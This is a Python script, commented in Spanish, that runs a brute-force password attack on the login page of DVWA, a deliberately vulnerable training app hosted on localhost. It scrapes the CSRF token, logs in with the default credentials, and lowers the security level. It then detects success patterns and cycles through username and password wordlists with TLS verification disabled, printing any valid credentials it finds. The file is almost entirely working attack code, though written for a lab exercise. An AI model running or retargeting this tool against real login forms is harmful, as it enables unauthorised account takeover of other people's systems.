import requests
import sys
import time 
import re

# Desactivar advertencias SSL
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

BASE_URL = "http://localhost:4280"
LOGIN_URL = f"{BASE_URL}/login.php"
BRUTE_URL = f"{BASE_URL}/vulnerabilities/brute/"
USER_FILE = "top-usernames-shortlist.txt"
PASS_FILE = "passwords.txt"
SECURITY_LEVEL = 'low'
# ---------------------

def read_wordlist(file_path):
    """Lee y retorna una lista de palabras desde un archivo."""
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"ERROR: Archivo no encontrado: {file_path}")
        sys.exit(1)

def print_request_headers(response, title=""):
    """Muestra solo los headers del request HTTP."""
    if title:
        print(f"\n{'='*60}")
        print(f"REQUEST HEADERS - {title}")
        print(f"{'='*60}")
    
    print(f"URL: {response.request.url}")
    print(f"Method: {response.request.method}")
    print(f"Status Code: {response.status_code}")
    
    print("\nHeaders del Request:")
    for key, value in response.request.headers.items():
        print(f"  {key}: {value}")
    
    print("\nCookies enviadas:")
    if response.request.headers.get('Cookie'):
        cookies = response.request.headers['Cookie'].split('; ')
        for cookie in cookies:
            print(f"  {cookie}")
    else:
        print("  No hay cookies")

def setup_dvwa_session():
    """Configura la sesión de DVWA con login inicial mejorado."""
    s = requests.Session()
    
    print("[*] Configurando sesión DVWA...")
    
    try:
        # 1. Obtener página de login
        print("  - Obteniendo página de login...")
        r_get = s.get(LOGIN_URL, verify=False, timeout=10)
        
        if r_get.status_code != 200:
            print(f"✗ Error HTTP {r_get.status_code} al obtener login")
            return None
        
        # 2. Buscar token CSRF
        print("  - Buscando token CSRF...")
        token_match = re.search(r'user_token[\s\S]*?value=[\'"]?([^\'">\s]+)', r_get.text)
        if token_match:
            user_token = token_match.group(1)
            print(f"  - Token encontrado: {user_token[:10]}...")
        else:
            user_token = ''
            print("  - No se encontró token CSRF")
        
        # 3. Login con credenciales por defecto
        print("  - Intentando login con admin:password...")
        login_data = {
            'username': 'admin',
            'password': 'password',
            'Login': 'Login',
            'user_token': user_token
        }
        
        r_login = s.post(LOGIN_URL, data=login_data, verify=False, allow_redirects=True, timeout=10)
        
        # 4. Verificar login exitoso de múltiples formas
        login_success = False
        
        # Verificar por redirección
        if 'index.php' in r_login.url:
            login_success = True
            print("  - ✓ Login exitoso (redirección a index.php)")
        
        # Verificar por cookies de sesión
        elif 'PHPSESSID' in s.cookies and len(s.cookies['PHPSESSID']) > 10:
            login_success = True
            print("  - ✓ Login exitoso (cookie de sesión establecida)")
        
        # Verificar por contenido de la página
        elif 'Dashboard' in r_login.text or 'dvwa' in r_login.text.lower():
            login_success = True
            print("  - ✓ Login exitoso (contenido de dashboard detectado)")
        
        if not login_success:
            print("✗ Login fallado. Posibles causas:")
            print("  - Credenciales incorrectas (admin:password)")
            print("  - DVWA no está corriendo en", BASE_URL)
            print("  - Problema de conexión")
            print("  - Revisa que DVWA esté instalado y configurado")
            return None
        
        # 5. Establecer nivel de seguridad
        s.cookies.set('security', SECURITY_LEVEL)
        print(f"  - ✓ Nivel de seguridad: {SECURITY_LEVEL}")
        
        return s
        
    except requests.exceptions.RequestException as e:
        print(f"✗ Error de conexión: {e}")
        print(f"  - Verifica que DVWA esté corriendo en {BASE_URL}")
        return None

def brute_force_attack_get():
    """Ataque de fuerza bruta usando método GET."""
    
    # 1. Preparar listas
    usernames = read_wordlist(USER_FILE)
    passwords = read_wordlist(PASS_FILE)
    
    print(f"[*] Listas cargadas: {len(usernames)} usuarios, {len(passwords)} contraseñas")
    
    # 2. Configurar sesión
    s = setup_dvwa_session()
    if not s:
        print("[!] No se pudo establecer sesión. Saliendo.")
        return []
    
    # 3. Primero identificar las credenciales correctas conocidas
    print("\n[*] Identificando patrón de respuesta...")
    
    # Probar credenciales CORRECTAS
    success_url = f"{BRUTE_URL}?username=admin&password=password&Login=Login"
    print(f"  - Probando credenciales correctas...")
    success_response = s.get(success_url, verify=False)
    
    # Probar credenciales INCORRECTAS  
    fail_url = f"{BRUTE_URL}?username=admin&password=wrongpass123&Login=Login"
    print(f"  - Probando credenciales incorrectas...")
    fail_response = s.get(fail_url, verify=False)
    
    # Analizar diferencias
    print("\n[*] Analizando diferencias...")
    
    # Buscar mensajes específicos de DVWA
    success_indicators = []
    failure_indicators = []
    
    # Patrones de éxito
    if "Welcome to the password protected area" in success_response.text:
        success_indicators.append("Welcome to the password protected area")
        print("  - ✓ Patrón éxito: 'Welcome to the password protected area'")
    
    if "success" in success_response.text.lower():
        success_indicators.append("success")
        print("  - ✓ Patrón éxito: 'success'")
    
    # Patrones de fallo
    if "Username and/or password incorrect" in fail_response.text:
        failure_indicators.append("Username and/or password incorrect")
        print("  - ✓ Patrón fallo: 'Username and/or password incorrect'")
    
    if "incorrect" in fail_response.text.lower():
        failure_indicators.append("incorrect")
        print("  - ✓ Patrón fallo: 'incorrect'")
    
    # Si no encontramos patrones claros, usar diferencia de longitud
    if not success_indicators:
        success_len = len(success_response.text)
        fail_len = len(fail_response.text)
        print(f"  - Longitud respuesta éxito: {success_len}")
        print(f"  - Longitud respuesta fallo: {fail_len}")
        
        if abs(success_len - fail_len) > 100:
            print("  - ✓ Usando diferencia de longitud como criterio")
            success_indicators.append("length_diff")
    
    if not success_indicators:
        print("  - ⚠ No se pudieron identificar patrones claros")
        return []
    
    # 4. Ejecutar ataque
    print(f"\n[*] Iniciando ataque de fuerza bruta por GET...")
    found_credentials = []
    attempts = 0
    
    for username in usernames:
        for password in passwords:
            attempts += 1
            
            # Construir URL GET
            target_url = f"{BRUTE_URL}?username={username}&password={password}&Login=Login"
            
            print(f"[{attempts}] Probando: {username}:{password}", end='\r')
            
            try:
                response = s.get(target_url, verify=False, timeout=5)
                
                # Verificar si es exitoso
                is_success = False
                
                for indicator in success_indicators:
                    if indicator == "length_diff":
                        # Comparar longitud con referencia
                        ref_len = len(success_response.text)
                        current_len = len(response.text)
                        if abs(current_len - ref_len) < 50:  # Margen de error
                            is_success = True
                            break
                    elif indicator in response.text:
                        is_success = True
                        break
                
                # También verificar que NO contenga indicadores de fallo
                if is_success:
                    for indicator in failure_indicators:
                        if indicator in response.text:
                            is_success = False
                            break
                
                if is_success:
                    print(f"\n[!!!] CREDENCIAL VÁLIDA ENCONTRADA: {username}:{password}")
                    # MOSTRAR SOLO HEADERS DEL REQUEST PARA CREDENCIALES VÁLIDAS
                    print_request_headers(response, f"Credencial Válida - {username}:{password}")
                    found_credentials.append((username, password))
                    
                    # Parar después de 2 credenciales
                    if len(found_credentials) >= 2:
                        print("[*] ¡Encontradas 2 credenciales! Finalizando...")
                        return found_credentials
                        
            except Exception as e:
                continue
            
            time.sleep(0.05)  # Pausa para no sobrecargar
    
    return found_credentials

if __name__ == "__main__":
    print("=== FUERZA BRUTA DVWA - MÉTODO GET ===")
    print("[*] Mostrando solo headers del request para credenciales válidas")
    
    start_time = time.time()
    valid_creds = brute_force_attack_get()
    end_time = time.time()
    
    print(f"\n[*] Tiempo total: {end_time - start_time:.2f} segundos")
    print("\n--- RESULTADOS FINALES ---")
    
    if valid_creds:
        print(f"✓ Credenciales válidas encontradas: {len(valid_creds)}")
        for i, (user, pwd) in enumerate(valid_creds, 1):
            print(f"  {i}. Usuario: {user}\tContraseña: {pwd}")
    else:
        print("✗ No se encontraron credenciales válidas")